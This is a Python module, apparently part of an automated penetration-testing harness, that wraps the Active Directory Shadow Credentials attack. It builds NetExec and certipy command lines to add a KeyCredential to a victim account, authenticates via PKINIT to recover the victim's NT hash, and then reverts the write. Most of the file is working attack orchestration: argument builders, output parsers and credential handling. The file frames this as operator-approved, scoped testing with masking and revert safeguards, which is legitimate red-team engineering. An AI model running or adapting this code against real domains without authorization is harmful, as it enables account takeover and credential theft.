"""Typed wrapper around the credentialed Shadow Credentials attack (THR ad/movement/kerberos/
shadow-credentials): write a KeyCredentialLink to a target you can modify, then PKINIT as that
target to recover its NT hash (certipy also writes a TGT ccache, which is shredded with the
workspace; only the unencrypted PFX and the NT hash reach the depot). This is the credentialed twin
of the relay's shadow-cred scenario (the relay path writes the key over a coerced NTLM relay and
produces a password-protected PFX; here we already hold a login that can write
msDS-KeyCredentialLink on the victim, e.g. via GenericWrite/GenericAll from a BloodHound edge).

THE ATTACK, in three runner-run steps driven by ONE login reveal:
  1. ADD   `nxc ldap <dc> -u <login> <secret> -M shadow-creds -o TARGET=<victim> ACTION=add`
           NetExec generates a self-signed cert, adds it as a KeyCredential on the victim's
           msDS-KeyCredentialLink (a single-value MODIFY_ADD -- neighboring keys untouched),
           and writes the matching PFX to disk (serialized with `NoEncryption()` -- no PFX
           password). It logs the added key's DeviceID and the PFX path.
  2. AUTH  `certipy auth -pfx <pfx> -dc-ip <dc> -username <victim> -domain <domain>`
           PKINIT with the cert, then UnPAC-the-hash: certipy recovers the victim's NT hash and
           writes a TGT ccache. Only the PFX and the NT hash reach the depot; the ccache is
           shredded with the workdir.
  3. REVERT `nxc ldap <dc> -u <login> <secret> -M shadow-creds -o TARGET=<victim> ACTION=remove
            DEVICE_ID=<the DeviceID step 1 added>`
           The exact key we added is deleted (MODIFY_DELETE of that raw value), so the victim's
           KeyCredentialLink is restored. Once removed, the stored PFX can no longer log in via
           `cert_auth` unless the KeyCredential remained on the object (e.g. failed revert). This
           is an AD WRITE, so the revert is MANDATORY and runs in the SAME runner job. A failed
           revert is surfaced loudly with the exact manual command (manual_revert_command); the
           DeviceID the key was given is the handle that makes the revert surgical rather than a
           blanket clear.

HYGIENE (structural, same as certipy/dcsync): the login secret is resolved from the depot at run
time, masked in every rendered/logged command, and passed verbatim only to exec. The PFX and the
recovered NT hash are SECRETS -- the parsers RETURN them so the runner can base64 the PFX and push
the NT hash to the encrypted depot, but this tool layer never logs them. The added DeviceID is
revert METADATA (not a secret): it rides the ChangeRecord so the window can be closed.

Like the other tool modules this is DATA, not free-form: the request model is the allowlist, every
flag is a field, no caller can pass a switch that does not exist, and the runner execs the argument
vector with no shell. Classified `intrusive`: writing to the directory and authenticating as the
victim is an active attack, gated by scope, the autonomy ceiling, and operator approval.

INTERFACES VERIFIED in container turboharness-runner-1:
  nxc shadow-creds (`nxc ldap -M shadow-creds --options` + module source
  /opt/nxc/lib/python3.13/site-packages/nxc/modules/shadow-creds.py):
    options TARGET / ACTION (list|add|info|remove|clear|backup|revert) / DEVICE_ID / JSONFILE;
    `add` logs  success "Added KeyCredential with device ID <guid> to <target>"  and
                highlight "PFX: <path>"  (PFX at $NXC_PATH/modules/shadow-creds/<target>_<guid>.pfx,
                serialized with NoEncryption -> no PFX password);
    `remove` needs DEVICE_ID and logs success "Removed KeyCredential <guid> from <target>".
    The DeviceID is a GUID in format-D, lowercased (credential.DeviceId.toFormatD().lower()).
  nxc ldap auth flags (`nxc ldap --help`): -u / -p / -H <[lm:]nt> / --aesKey / -k / -d / -M / -o.
  certipy 5.1.0 auth (`certipy auth -h` + commands/auth.py): -pfx -dc-ip -username -domain; it logs
    "Got hash for '<upn>': <lm>:<nt>" (auth.py:889) and "Wrote credential cache to '<path>'"
    (auth.py:721) -- the exact lines turboharness.tools.certipy.parse_auth_outcome already parses,
    which this module reuses rather than re-deriving.
"""

from __future__ import annotations

import ipaddress
import re
from enum import Enum

from pydantic import BaseModel, ConfigDict, Field, field_validator, model_validator

from .ticketlogin import TicketLogin
from .logins import sam

from ..policy.scope import ActionClass
from . import certipy as cp  # reuse the verified `certipy auth` outcome parser (NT hash + ccache)

# Writing a KeyCredential and PKINIT-ing as the victim is an active attack, not a read.
ACTION_CLASS = ActionClass.intrusive

_SAFE_ARG = re.compile(r"^[A-Za-z0-9_.,:/@=-]+$")  # structural args only, never the secret
_CONTROL = re.compile(r"[\x00-\x1f\x7f]")
_HEX = re.compile(r"^[0-9a-fA-F]+$")
_FQDN = re.compile(
    r"^(?=.{1,253}$)[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?"
    r"(\.[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?)*$"
)
_USERNAME = re.compile(r"^[^@\s\\/:*?\"<>|\x00-\x1f]{1,256}(@[A-Za-z0-9_.-]{1,253})?$")
# a sAMAccountName of the victim: letters/digits/._- and an optional trailing $ (computer account).
# Strict: no spaces, no domain, no control characters -- so a crafted target cannot smuggle a flag.
_SAM = re.compile(r"^[A-Za-z0-9._-]{1,64}\$?$")
_LOOT_ID = re.compile(r"^[A-Za-z0-9_-]{1,64}$")
# a KeyCredential DeviceID as NetExec prints it: a GUID in format-D (8-4-4-4-12), any case.
_GUID = re.compile(r"^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$")
_BLANK_LM = "aad3b435b51404eeaad3b435b51404ee"  # the empty-LM placeholder impacket/nxc expect

# NetExec log lines (prefixed with the protocol/host/port columns, so we SEARCH the message text).
# Anchored on the exact success/highlight strings in shadow-creds.py (`add`/`remove`).
_ADDED = re.compile(
    r"Added KeyCredential with device ID\s+"
    r"(?P<device_id>[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12})"
    r"\s+to\s+(?P<target>\S+)"
)
_PFX = re.compile(r"PFX:\s*(?P<path>\S+\.pfx)")
_REMOVED = re.compile(
    r"Removed KeyCredential\s+"
    r"(?P<device_id>[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12})"
    r"\s+from\s+(?P<target>\S+)"
)


class ShadowCredRequest(TicketLogin):
    """A runnable Shadow Credentials op: the DC, the login (one secret) that can write the victim's
    msDS-KeyCredentialLink, the victim to target, and whether to chain `certipy auth` to recover the
    NT hash. The PFX it writes and the NT hash it recovers are produced by the runner and NEVER ride
    this model."""

    model_config = ConfigDict(extra="forbid")

    domain: str
    username: str            # the login that holds write access over the victim's key credential
    dc_ip: str               # -dc-ip / the nxc ldap host: the DC's address; the plan's policy target
    target: str              # the victim sAMAccountName we add a KeyCredential to (user or computer$)
    authenticate: bool = True  # chain `certipy auth` on the PFX to recover the victim NT hash (TGT ccache is shredded)
    # exactly one secret (the login)
    password: str | None = None
    nt_hash: str | None = None
    lm_hash: str | None = None
    aes_key: str | None = None
    use_ccache: bool = False
    timeout: int = Field(default=60, ge=1, le=600)

    @field_validator("domain")
    @classmethod
    def _domain(cls, value: str) -> str:
        value = value.strip().rstrip(".").lower()
        if not _FQDN.match(value) or "." not in value:
            raise ValueError("domain must be a fully qualified AD domain, e.g. corp.example")
        return value

    @field_validator("username")
    @classmethod
    def _username(cls, value: str) -> str:
        value = value.strip()
        if not _USERNAME.match(value):
            raise ValueError("username: sAMAccountName or user@domain, no spaces or control characters")
        return value

    @field_validator("dc_ip")
    @classmethod
    def _dc_ip(cls, value: str) -> str:
        return str(ipaddress.ip_address(value.strip()))

    @field_validator("target")
    @classmethod
    def _target(cls, value: str) -> str:
        value = value.strip()
        if not _SAM.match(value):
            raise ValueError("target: a victim sAMAccountName (user or computer$), no domain or spaces")
        return value

    @field_validator("password")
    @classmethod
    def _password(cls, value: str | None) -> str | None:
        if value is None:
            return None
        if _CONTROL.search(value) or not value:
            raise ValueError("password must not be empty or contain control characters")
        return value

    @field_validator("nt_hash", "lm_hash")
    @classmethod
    def _nt(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) != 32 or not _HEX.match(value):
            raise ValueError("hash must be 32 hex characters (one half of an LM:NT pair)")
        return value

    @field_validator("aes_key")
    @classmethod
    def _aes(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) not in (32, 64) or not _HEX.match(value):
            raise ValueError("aes_key must be 32 (AES-128) or 64 (AES-256) hex characters")
        return value

    @model_validator(mode="after")
    def _one_secret(self) -> ShadowCredRequest:
        if sum([self.password is not None, self.nt_hash is not None, self.aes_key is not None,
                self.use_ccache]) != 1:
            raise ValueError("give exactly one of: password, nt_hash, aes_key, use_ccache")
        if self.lm_hash is not None and self.nt_hash is None:
            raise ValueError("lm_hash only pairs with nt_hash")
        return self

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def _hashes(self) -> str:
        return f"{self.lm_hash or _BLANK_LM}:{self.nt_hash}"

    def login(self) -> str:
        """The -u value. It is given next to -d, so it is the sAMAccountName: this used to build a UPN
        (user@domain) here, which nxc hands to the bind unchanged, so the login was always refused."""
        return sam(self.username)


class ShadowCredSpec(BaseModel):
    """The persistable part of a Shadow Credentials op: everything but the secret. The plan on disk
    and the evidence log never hold a credential, so the plan stores this and names a depot item
    (credential_id) for the login; the engine reveals it at run time and calls to_request(). dc_ip
    is the plan's policy target (scope + the egress lock check it)."""

    model_config = ConfigDict(extra="forbid")

    domain: str
    username: str
    credential_id: str       # the depot loot item holding the login password / NT hash / AES key
    dc_ip: str
    target: str
    authenticate: bool = True
    timeout: int = Field(default=60, ge=1, le=600)

    _domain = field_validator("domain")(ShadowCredRequest._domain.__func__)
    _username = field_validator("username")(ShadowCredRequest._username.__func__)
    _dc_ip = field_validator("dc_ip")(ShadowCredRequest._dc_ip.__func__)
    _target = field_validator("target")(ShadowCredRequest._target.__func__)

    @field_validator("credential_id")
    @classmethod
    def _credential(cls, value: str) -> str:
        value = value.strip()
        if not _LOOT_ID.match(value):
            raise ValueError("credential_id must be a depot loot id")
        return value

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def to_request(self, **secret) -> ShadowCredRequest:
        """Build the runnable request by adding exactly one secret keyword (password=, nt_hash=
        [+lm_hash=], aes_key=, or use_ccache=True) resolved from the depot."""
        return ShadowCredRequest(
            domain=self.domain, username=self.username, dc_ip=self.dc_ip, target=self.target,
            authenticate=self.authenticate, timeout=self.timeout, **secret,
        )


def _nxc_auth_tail(req: ShadowCredRequest, *, mask: bool) -> list[str]:
    """The shared `-u <login> <secret> -d <domain>` tail every nxc ldap invocation here takes.
    mask=True stars the login secret; -k/--use-kcache carries no secret of its own."""
    stars = "********"
    argv = ["-u", req.login()]
    if req.password is not None:
        argv += ["-p", stars if mask else req.password]
    elif req.nt_hash is not None:
        argv += ["-H", stars if mask else req._hashes()]
    elif req.aes_key is not None:
        argv += ["--aesKey", stars if mask else req.aes_key]
    else:  # use_ccache -- a ticket already in the environment
        argv += ["-k", "--use-kcache"]
    argv += ["-d", req.domain]
    return argv


def _guard(argv: list[str], req: ShadowCredRequest, extra_exempt: set[str]) -> list[str]:
    """Injection guard: structural args must be SAFE; the login secret, the computed login (which
    may legitimately carry '$' for a machine account), and the -o KEY=VALUE tokens that embed the
    victim name (also possibly '$'-bearing) are exempt -- each is one shell-free argv element."""
    stars = "********"
    exempt = {req.password, req.aes_key, req._hashes() if req.nt_hash else None, stars,
              req.login(), req.username} | extra_exempt
    for arg in argv:
        if arg in exempt:
            continue
        if not _SAFE_ARG.match(arg):
            raise ValueError(f"refusing unsafe argument: {arg!r}")
    return argv


def build_add_argv(req: ShadowCredRequest, *, mask: bool = False) -> list[str]:
    """STEP 1 -- the WRITE. `nxc ldap <dc> -u <login> <secret> -d <domain> -M shadow-creds
    -o TARGET=<victim> ACTION=add`. NetExec mints a cert, adds it to the victim's
    msDS-KeyCredentialLink, and writes the PFX. mask=True stars the login secret. No shell."""
    target_opt = f"TARGET={req.target}"
    argv = ["nxc", "ldap", req.dc_ip]
    argv += _nxc_auth_tail(req, mask=mask)
    argv += ["-M", "shadow-creds", "-o", target_opt, "ACTION=add"]
    return _guard(argv, req, {target_opt})


def build_remove_argv(req: ShadowCredRequest, *, device_id: str, mask: bool = False) -> list[str]:
    """STEP 3 -- the REVERT. `nxc ldap <dc> -u <login> <secret> -d <domain> -M shadow-creds
    -o TARGET=<victim> ACTION=remove DEVICE_ID=<device_id>`. Deletes EXACTLY the key step 1 added
    (keyed on its DeviceID), leaving any other KeyCredential on the victim untouched. mask stars the
    login secret. The runner RUNS this in the same job; manual_revert_command mirrors it for the
    operator if it fails."""
    device_id = device_id.strip().lower()
    if not _GUID.match(device_id):
        raise ValueError("device_id must be a KeyCredential DeviceID GUID (8-4-4-4-12)")
    target_opt = f"TARGET={req.target}"
    device_opt = f"DEVICE_ID={device_id}"
    argv = ["nxc", "ldap", req.dc_ip]
    argv += _nxc_auth_tail(req, mask=mask)
    argv += ["-M", "shadow-creds", "-o", target_opt, "ACTION=remove", device_opt]
    return _guard(argv, req, {target_opt, device_opt})


def build_auth_argv(req: ShadowCredRequest, *, pfx_path: str) -> list[str]:
    """STEP 2 -- `certipy auth -pfx <pfx> -dc-ip <dc> -username <victim> -domain <domain>`. PKINIT
    with the minted cert, then UnPAC-the-hash. No secret of OURS here (the cert IS the credential);
    username is the victim (the PFX has no UPN SAN, so we name it) and may carry '$' for a computer.
    pfx_path is a runner-chosen path. No shell."""
    username = req.target  # the identity the KeyCredential cert authenticates as
    argv = ["certipy", "auth", "-pfx", pfx_path, "-dc-ip", req.dc_ip,
            "-username", username, "-domain", req.domain]
    exempt = {pfx_path, username}
    for arg in argv:
        if arg in exempt:
            continue
        if not _SAFE_ARG.match(arg):
            raise ValueError(f"refusing unsafe argument: {arg!r}")
    return argv


def render_command(req: ShadowCredRequest) -> str:
    """The command line for the operator (plan.command): the ADD step, with the login masked."""
    return " ".join(build_add_argv(req, mask=True))


def manual_revert_command(req: ShadowCredRequest, *, device_id: str) -> str:
    """The exact REMOVE command, masked -- surfaced to the operator when the auto-revert FAILS so
    the victim is never left with an attacker-controlled KeyCredential and no stated way back."""
    return " ".join(build_remove_argv(req, device_id=device_id, mask=True))


def parse_add(stdout: str) -> dict:
    """What STEP 1 produced. device_id is the added KeyCredential's DeviceID -- revert METADATA (the
    handle build_remove_argv deletes; safe to log). pfx_path points at the minted cert+key, a SECRET
    the runner base64s for the depot and shreds. ok is True only when the AD write succeeded (the
    'Added KeyCredential' success line prints only after the directory modify, not for a PFX that was
    merely generated-then-retained on a failed write)."""
    out: dict = {"ok": False, "device_id": None, "target": None, "pfx_path": None}
    m = _ADDED.search(stdout)
    if m:
        out["ok"] = True
        out["device_id"] = m.group("device_id").lower()
        out["target"] = m.group("target")
    p = _PFX.search(stdout)
    if p:
        out["pfx_path"] = p.group("path")  # SECRET -> depot; never logged by this layer
    return out


def parse_remove(stdout: str) -> dict:
    """Did STEP 3 (the revert) delete the key? ok + the DeviceID that was removed, so the runner can
    assert it matches the one it added before marking the ChangeRecord reverted."""
    out: dict = {"ok": False, "device_id": None, "target": None}
    m = _REMOVED.search(stdout)
    if m:
        out["ok"] = True
        out["device_id"] = m.group("device_id").lower()
        out["target"] = m.group("target")
    return out


def parse_auth(stdout: str) -> dict:
    """What STEP 2 recovered, via the VERIFIED certipy-auth parser: the victim NT hash (SECRET ->
    depot) + the TGT ccache path (written in the clear on the runner, shredded with the workdir, not
    stored). Reused from turboharness.tools.certipy so the 'Got hash for ...' / 'Wrote credential
    cache to ...' regexes live in exactly one place."""
    return cp.parse_auth_outcome(stdout)


def change_record(req: ShadowCredRequest, *, device_id: str, reverted: bool) -> dict:
    """The ChangeRecord for the AD write: what was written, how to undo it, and whether the undo
    succeeded. Metadata only -- the victim name and the added DeviceID, never the PFX or NT hash.
    The revert_hint is the masked manual remove command, safe for the evidence log."""
    return {
        "kind": "msDS-KeyCredentialLink",
        "object": req.target,
        "value": device_id.lower(),  # the added key's DeviceID: revert metadata, not a secret
        "revert_hint": manual_revert_command(req, device_id=device_id),
        "reverted": reverted,
    }
